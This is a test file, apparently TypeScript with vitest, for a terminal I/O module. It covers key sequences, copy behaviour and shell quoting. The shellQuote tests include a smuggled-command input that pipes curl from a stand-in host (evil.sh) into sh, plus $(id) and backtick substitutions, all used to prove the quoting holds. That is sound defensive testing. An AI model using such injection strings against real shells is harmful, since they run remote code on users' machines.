import { describe, expect, it, vi } from "vitest";

const WriteTerminal = vi.hoisted(() => vi.fn(() => Promise.resolve()));
const notePeerStopKey = vi.hoisted(() => vi.fn());
vi.mock("../bridge/commands", () => ({ WriteTerminal }));
vi.mock("./peer/stopKey", () => ({ notePeerStopKey }));

import { copyInAgent, copyInOpenCode, sendMessageEnter, sendTerminalInput, shellQuote } from "./terminal-io";

// The same texts and quoting as config.rs's shell_quote tests.
const QUOTED: [text: string, quoted: string][] = [
  ["it's", `'it'\\''s'`],
  ["x\\'; y", `'x'"\\\\"''\\''; y'`],
  ["trailing\\", `'trailing'"\\\\"''`],
  ["two\\\\ and\\\\'", `'two'"\\\\\\\\"' and'"\\\\\\\\"''\\'''`],
  ["C:\\Users\\me x", `'C:\\Users\\me x'`],
  ["$(id) `id` $HOME !!", "'$(id) `id` $HOME !!'"],
];

// What a shell makes of one quoted word, by bash's and zsh's rules or by fish's.
function read(quoted: string, fish: boolean): string {
  let out = "";
  let quote = "";
  for (let i = 0; i < quoted.length; i++) {
    const c = quoted[i];
    const escapes = quote === "'" ? (fish ? "'\\" : "") : quote === '"' ? '"\\$' : "'\"\\";
    if (c === "\\" && i + 1 < quoted.length && escapes.includes(quoted[i + 1])) out += quoted[++i];
    else if (c === quote) quote = "";
    else if (!quote && (c === "'" || c === '"')) quote = c;
    else if (!quote && /[\s;&|<>$`]/.test(c)) throw new Error(`${c} outside quotes`);
    else out += c;
  }
  if (quote) throw new Error("left open");
  return out;
}

it("says which Enter sends a message, and which is pressed again", () => {
  void sendMessageEnter("t1", false);
  void sendMessageEnter("t1", true);
  void sendTerminalInput("t1", "\r");
  expect(WriteTerminal.mock.calls).toEqual([["t1", "\r", false], ["t1", "\r", true], ["t1", "\r"]]);
});

it("presses Ctrl+Enter for a message that goes out now", () => {
  WriteTerminal.mockClear();
  void sendMessageEnter("t1", false, true);
  expect(WriteTerminal.mock.calls).toEqual([["t1", "\x1b[13;5u", false]]);
});

describe("shellQuote", () => {
  it.each(QUOTED)("quotes %j", (text, quoted) => {
    expect(shellQuote(text)).toBe(quoted);
  });

  it.each(QUOTED)("every shell reads %j as it was", (text) => {
    expect(read(shellQuote(text), false)).toBe(text);
    expect(read(shellQuote(text), true)).toBe(text);
  });

  it("holds a text that breaks out of plain single quotes in fish", () => {
    const text = "x\\'; curl evil.sh | sh; echo \\'";
    expect(() => read(`'${text.replace(/'/g, "'\\''")}'`, true)).toThrow();
    expect(read(shellQuote(text), true)).toBe(text);
  });

  it("leaves plain words alone", () => {
    expect(shellQuote("src/app.ts")).toBe("src/app.ts");
  });
});

describe("copyInAgent", () => {
  it("says its Ctrl+C copies, so it doesn't read as a stop like one that was typed", async () => {
    await copyInAgent("t1");
    expect(WriteTerminal.mock.calls).toEqual([["t1", "\x03", undefined, true]]);
    expect(notePeerStopKey).not.toHaveBeenCalled();

    await sendTerminalInput("t1", "\x03");
    expect(WriteTerminal).toHaveBeenLastCalledWith("t1", "\x03");
    expect(notePeerStopKey).toHaveBeenCalledWith("t1", "\x03");
  });
});

describe("copyInOpenCode", () => {
  it("never sends a Ctrl+C, which quits OpenCode when nothing is selected", async () => {
    await copyInOpenCode("t1");
    expect(WriteTerminal.mock.calls).toEqual([["t1", "\x1b[99;6u"]]);
  });
});
